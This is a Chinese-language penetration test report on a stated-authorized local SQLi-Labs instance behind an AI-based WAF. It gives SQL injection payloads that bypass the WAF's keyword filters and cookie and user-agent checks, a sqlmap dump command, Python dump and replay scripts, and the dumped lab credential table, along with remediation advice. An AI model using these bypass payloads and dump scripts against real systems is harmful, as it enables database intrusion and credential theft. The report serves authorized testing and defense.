# 授权靶机渗透报告

## 1. 目标与授权

- 目标：`http://192.168.140.172/sql/sql/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 时间窗：2026-12-10 07:22 - 07:33 (UTC-5)
- 测试环境：本地靶场（SQLi-Labs），前置 Pingora AI WAF（静态规则关闭）
- 结论：**SQL 注入成立，WAF 可被绕过并完整脱库**（无需 user/root flag，目标是 Web 层证明）

## 2. 攻击链

```text
HTTP 指纹 → 单引号确认注入 → 发现 WAF 只拦 and/or/union/函数/注释
→ 用 || 与字符串/ LIKE 布尔表达式绕过 → 手工脱 users 表
→ 发现 Cookie/UA/Referer 未被检查、sqlmap UA 被黑名单
→ 换随机 UA + Cookie 注入，sqlmap 自动 UNION 脱库
```

## 3. 信息收集

| 端口 | 服务 | 版本 | 备注 |
| --- | --- | --- | --- |
| 80/tcp | http | Apache 2.4.23 (Win32) PHP 5.4.45 | Pingora WAF 前置 |

- 首页 `/sql/sql/` 为 SQLi-Labs 索引，Less-1..Less-22。
- 数据库：MySQL >= 5.1，schema `security`，表 `users`。
- WAF 拦截页：`Server: Pingora`，`403 Request blocked by WAF.`

## 4. 漏洞验证

### 4.1 注入点存在

```http
GET /sql/sql/Less-1/?id=1'
```

```text
You have an error in your SQL syntax; ... near ''1'' LIMIT 0,1
```

单引号即可触发 MySQL 报错，说明后端拼接 SQL，且 WAF 未拦截/未屏蔽错误。

### 4.2 WAF 拦截范围（403）

```text
?id=1 and 1=1
?id=1' or 1=1--+
?id=-1 union select 1,2,3
?id=1' and sleep(3)--+
?id=1' and ascii(substr(@@version,1,1))>52--+
?id=1' --  /  #  /  /*
```

均返回 403（Pingora）。

### 4.3 WAF 绕过（200）

`Less-1` 的 `id` 参数：

```http
GET /sql/sql/Less-1/?id=999'||'a'='a        -> 200 返回 Dumb（真）
GET /sql/sql/Less-1/?id=999'||'a'='b        -> 200 无数据（假）
```

利用行过滤直接读取数据（不使用 SELECT/UNION/AND/函数/注释）：

```http
GET /sql/sql/Less-1/?id=999'||(id=2)||'
```

```text
Your Login name:Angelina<br>Your Password:I-kill-you
```

布尔乘法代替 AND、LIKE/REGEXP 代替 substr/ascii 同样可用：

```http
?id=999'||((id=1)*(password like 'D%'))||'   -> 命中 id=1
?id=999'||username like 'A%'||'              -> Angelina
```

## 5. 数据外泄结果

手工脚本 `dump_rows.py`（见附录 A）遍历 `(id=N)`，13 行全部泄露：

| id | username | password |
| --- | --- | --- |
| 1 | Dumb | Dumb |
| 2 | Angelina | I-kill-you |
| 3 | Dummy | p@ssword |
| 4 | secure | crappy |
| 5 | stupid | stupidity |
| 6 | superman | genious |
| 7 | batman | mob!le |
| 8 | admin | admin |
| 9 | admin1 | admin1 |
| 10 | admin2 | admin2 |
| 11 | admin3 | admin3 |
| 12 | dhakkan | dumbo |
| 14 | admin4 | admin4 |

证据：`artifacts/users_dump.json`、`artifacts/raw_id1.html`、`artifacts/raw_id2.html`、
`artifacts/sqlmap/192.168.140.172/dump/security/users.csv`。

## 6. WAF 覆盖缺口

1. **Cookie 头完全不检查**
   ```http
   GET /sql/sql/Less-20/
   Cookie: uname=1' or 1=1-- -
   ```
   返回 200 并泄露 `Dumb:Dumb`；同样的字符串放在 URL 会被 403。
2. **User-Agent / Referer / X-Forwarded-For 内容不检查**：经典 payload 放头部均为 200。
3. **UA 黑名单过于简单**：UA 含 `sqlmap` 即 403（即使请求本身无害）；
   换成浏览器 UA 即 200。
4. **不识别 `||`、字符串比较、`LIKE`/`REGEXP`、布尔乘法**，可绕过后做布尔盲注/行过滤脱库。
5. **错误回显未关闭**，`?id=1'` 直接返回 MySQL 报错。

### sqlmap 自动化验证

```bash
sqlmap -u "http://192.168.140.172/sql/sql/Less-20/" \
  --cookie="uname=1*" --random-agent --batch \
  --dbms=mysql --level=2 --risk=1 --technique=BEU \
  --dump -D security -T users
```

结果：识别 `Generic UNION query (NULL) - 4 columns`，成功导出 13 条记录，
全程仅 1 次 403。说明用未被检查的 Cookie 头 + 随机 UA 可让标准 UNION
payload 通过 WAF。

## 7. 修复建议

- **统一解码后检测所有输入源**：query、body、Cookie、UA、Referer、XFF 等。
- **不要只靠关键字/正则**：对 `||`、`&&`、`LIKE`、`REGEXP`、布尔运算、
  括号组合、编码变形做语义归一化后再判定。
- **参数化查询**：根因修复，WAF 只做纵深防御。
- **关闭详细 SQL 报错**，统一错误页。
- **不要用 UA 黑名单**（`sqlmap` 等）作为安全控制；可被 `--random-agent` 秒绕。
- **对重复参数**（HPP）取一致值或直接拒绝。
- 建议对 `id` 参数做数字类型强校验（正例白名单）。
- 关联凭据（`admin/admin` 等）视为已泄露，需更换。

## 8. 失败与放弃的路径

| 路径 | 结果 | 放弃原因 |
| --- | --- | --- |
| `and/or/union/select/sleep/函数/注释` | 403 | WAF 关键字规则有效 |
| Less-11 POST 登录绕过 | 未成功 | 密码条件仍参与 AND；非目标必需 |
| sqlmap 默认 UA | 1819x 403 | UA 被黑名单，改随机 UA 后成功 |

## 9. 清理

- 未上传 webshell、未建立反弹 shell。
- 未修改目标任何配置/数据（仅 SELECT 读取）。
- 本地仅保留证据文件。
- 无残留监听/隧道/后台进程。

## 10. 证据索引

| 文件 | 内容 |
| --- | --- |
| `report/report.md` | 本报告（含攻击脚本） |
| `report/replay_test.py` | 12 用例 × 3 次重放脚本 |
| `report/replay_evidence.txt` | 重放结果（12/12 PASS） |
| `report/replay_evidence.json` | 重放结果（结构化） |
| `report/replay_dump.txt` | 脱库重放输出 |
| `engagements/.../artifacts/evidence_http.txt` | 403 拦截 vs 200 绕过、Cookie 注入、UA 黑名单原始响应 |
| `engagements/.../artifacts/users_dump.json` | 手工布尔过滤脱库结果 |
| `engagements/.../artifacts/raw_id1.html` / `raw_id2.html` | 原始响应（含 URL） |
| `engagements/.../artifacts/sqlmap/.../users.csv` | sqlmap 自动脱库 |
| `engagements/.../state/findings.md` / `attempts.md` | 结论与尝试记录 |

---

## 附录 A：手工脱库脚本 `dump_rows.py`

> 路径：`engagements/http___192.168.140.172_sql_sql_/artifacts/dump_rows.py`
> 原理：`id=999'||(id=N)||'`，应用回显命中行，从而直接读出 username/password。
> 不使用 `AND / OR / UNION / SELECT / 函数 / 注释`，WAF 规则不触发。

```python
#!/usr/bin/env python3
"""Full users-table dump through the AI WAF on SQLi-Labs Less-1.

Bypass primitive:  id=999'||(<condition>)||'
The application echoes the matched row, so selecting a row by id leaks
username + password directly.  No AND / OR / UNION / SELECT / function /
comment is used, so none of the WAF signatures fire.
"""
import json, re, urllib.parse, urllib.request

BASE = "http://192.168.140.172/sql/sql/Less-1/"
OUT = "/root/Desktop/baji/engagements/http___192.168.140.172_sql_sql_/artifacts/"


def fetch(n: int):
    payload = f"999'||(id={n})||'"
    url = BASE + "?id=" + urllib.parse.quote(payload, safe="")
    with urllib.request.urlopen(url, timeout=15) as r:
        return r.status, r.read().decode("utf-8", "replace"), url


def main():
    rows = []
    for n in range(1, 21):
        try:
            code, body, url = fetch(n)
        except Exception as e:  # noqa: BLE001
            print(f"[-] id={n}: {e}")
            continue
        m = re.search(r"Login name:([^<]*)<br>Your Password:([^<]*)", body)
        if m:
            rows.append({"id": n, "username": m.group(1), "password": m.group(2)})
            print(f"[+] id={n:<2} {m.group(1)}:{m.group(2)}  ({code})")
        else:
            print(f"[ ] id={n:<2} no row")

    with open(OUT + "users_dump.json", "w") as fh:
        json.dump(rows, fh, indent=2)

    # keep raw evidence for two rows
    for n in (1, 2):
        code, body, url = fetch(n)
        with open(OUT + f"raw_id{n}.html", "w") as fh:
            fh.write(f"# {url}\n# HTTP {code}\n\n{body}")


if __name__ == "__main__":
    main()
```

## 附录 B：重放脚本 `replay_test.py`

> 路径：`report/replay_test.py`
> 12 个用例各发送 3 次，3 次结果一致才判 PASS。

```python
#!/usr/bin/env python3
"""Replay the SQLi / WAF-bypass PoCs against the lab target.

Each case is sent 3 times; a case passes only if all 3 runs agree.
Outputs: report/replay_evidence.txt and report/replay_evidence.json
"""
import json
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.140.172/sql/sql/"
REPEAT = 3
OUT_TXT = "/root/Desktop/baji/report/replay_evidence.txt"
OUT_JSON = "/root/Desktop/baji/report/replay_evidence.json"


def do(method="GET", path="/sql/sql/Less-1/", query="", data=None, headers=None):
    url = "http://192.168.140.172" + path + (("?" + query) if query else "")
    hdrs = {"User-Agent": "Mozilla/5.0 replay/1.0"}
    if headers:
        hdrs.update(headers)
    body = data.encode() if isinstance(data, str) else data
    req = urllib.request.Request(url, data=body, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def summarize(status, body):
    blocked = "Request blocked by WAF" in body
    err = bool(re.search(r"You have an error in your SQL syntax", body))
    mu = re.search(r"Login name:\s*([^<\s]*)", body)
    mp = re.search(r"Password:\s*([^<\s]*)", body)
    leak = f"{mu.group(1)}:{mp.group(1)}" if (mu and mp) else None
    return blocked, err, leak


CASES = [
    # name, kwargs, expectation
    ("baseline_benign", dict(query="id=1"), "200 + Dumb"),
    ("classic_and_blocked", dict(query="id=1%20and%201=1"), "403 blocked"),
    ("classic_union_blocked", dict(query="id=-1%20union%20select%201,2,3"), "403 blocked"),
    ("quote_error_disclosure", dict(query="id=1%27"), "200 + SQL error"),
    ("bypass_true", dict(query="id=999%27%7C%7C%27a%27=%27a"), "200 + Dumb"),
    ("bypass_false", dict(query="id=999%27%7C%7C%27a%27=%27b"), "200 + no row"),
    ("row_leak_admin", dict(query="id=999%27%7C%7C(id=8)%7C%7C%27"), "200 + admin:admin"),
    ("cookie_classic", dict(path="/sql/sql/Less-20/",
                            headers={"Cookie": "uname=1' or 1=1-- -"}),
     "200 + Dumb:Dumb (header not inspected)"),
    ("ua_sqlmap_blocked", dict(path="/sql/sql/Less-20/",
                               headers={"Cookie": "uname=1",
                                        "User-Agent": "sqlmap/1.10.10#stable"}),
     "403 blocked by UA"),
    ("ua_random_bypass", dict(path="/sql/sql/Less-20/",
                              headers={"Cookie": "uname=1' or 1=1-- -",
                                       "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Chrome/120"}),
     "200 + Dumb:Dumb"),
    ("post_classic_blocked", dict(method="POST", path="/sql/sql/Less-11/",
                                  data="uname=1%27%20or%201=1--%20-&pass=1"),
     "403 blocked"),
    ("hpp_last_param", dict(query="id=1&id=999%27%7C%7C(id=2)%7C%7C%27"),
     "200 + Angelina (last param used)"),
]


def main():
    lines = ["# Replay evidence", ""]
    results = []
    for name, kw, expect in CASES:
        runs = []
        for _ in range(REPEAT):
            st, body = do(**kw)
            blocked, err, leak = summarize(st, body)
            runs.append({"status": st, "blocked": blocked, "sql_error": err, "leak": leak})
        agree = all(r == runs[0] for r in runs)
        verdict = "PASS" if agree else "FLAKY"
        r0 = runs[0]
        detail = ("blocked" if r0["blocked"] else
                  ("sqlerror" if r0["sql_error"] else (r0["leak"] or "no-row")))
        line = f"[{verdict}] {name:24} {REPEAT}x HTTP {r0['status']:<3} {detail:<22} expect: {expect}"
        print(line)
        lines.append(line)
        results.append({"case": name, "expect": expect, "runs": runs, "agree": agree})
    with open(OUT_TXT, "w") as fh:
        fh.write("\n".join(lines) + "\n")
    with open(OUT_JSON, "w") as fh:
        json.dump(results, fh, indent=2)
    print("\nwritten:", OUT_TXT)


if __name__ == "__main__":
    main()
```

## 附录 C：关键手工命令（可直接重放）

```bash
# 1) 单引号：确认注入 + 报错泄露
curl -i "http://192.168.140.172/sql/sql/Less-1/?id=1%27"

# 2) 经典 payload：被 WAF 拦截（403）
curl -i "http://192.168.140.172/sql/sql/Less-1/?id=1%20and%201=1"
curl -i "http://192.168.140.172/sql/sql/Less-1/?id=-1%20union%20select%201,2,3"

# 3) || 布尔真/假（200）
curl "http://192.168.140.172/sql/sql/Less-1/?id=999%27%7C%7C%27a%27=%27a"
curl "http://192.168.140.172/sql/sql/Less-1/?id=999%27%7C%7C%27a%27=%27b"

# 4) 行过滤脱库：泄露 admin:admin
curl "http://192.168.140.172/sql/sql/Less-1/?id=999%27%7C%7C(id=8)%7C%7C%27"

# 5) Cookie 头未检查：经典 payload 直接成功（Less-20）
curl -A "curl/8.22.0" \
  -H "Cookie: uname=1' or 1=1-- -" \
  "http://192.168.140.172/sql/sql/Less-20/"

# 6) UA 黑名单：sqlmap UA 被 403（即使请求无害）
curl -o /dev/null -w "%{http_code}\n" \
  -A "sqlmap/1.10.10#stable" -H "Cookie: uname=1" \
  "http://192.168.140.172/sql/sql/Less-20/"

# 7) sqlmap 走未检查的 Cookie + 随机 UA，自动 UNION 脱库
sqlmap -u "http://192.168.140.172/sql/sql/Less-20/" \
  --cookie="uname=1*" --random-agent --batch \
  --dbms=mysql --level=2 --risk=1 --technique=BEU \
  --dump -D security -T users
```

## 附录 D：重放结果（12/12 PASS）

```text
[PASS] baseline_benign          3x HTTP 200 Dumb:Dumb
[PASS] classic_and_blocked      3x HTTP 403 blocked
[PASS] classic_union_blocked    3x HTTP 403 blocked
[PASS] quote_error_disclosure   3x HTTP 200 sqlerror
[PASS] bypass_true              3x HTTP 200 Dumb:Dumb
[PASS] bypass_false             3x HTTP 200 no-row
[PASS] row_leak_admin           3x HTTP 200 admin:admin
[PASS] cookie_classic           3x HTTP 200 Dumb:Dumb
[PASS] ua_sqlmap_blocked        3x HTTP 403 blocked
[PASS] ua_random_bypass         3x HTTP 200 Dumb:Dumb
[PASS] post_classic_blocked     3x HTTP 403 blocked
[PASS] hpp_last_param           3x HTTP 200 Angelina:I-kill-you
```

脱库重放：13 条记录（id=1..12,14）与首次结果完全一致。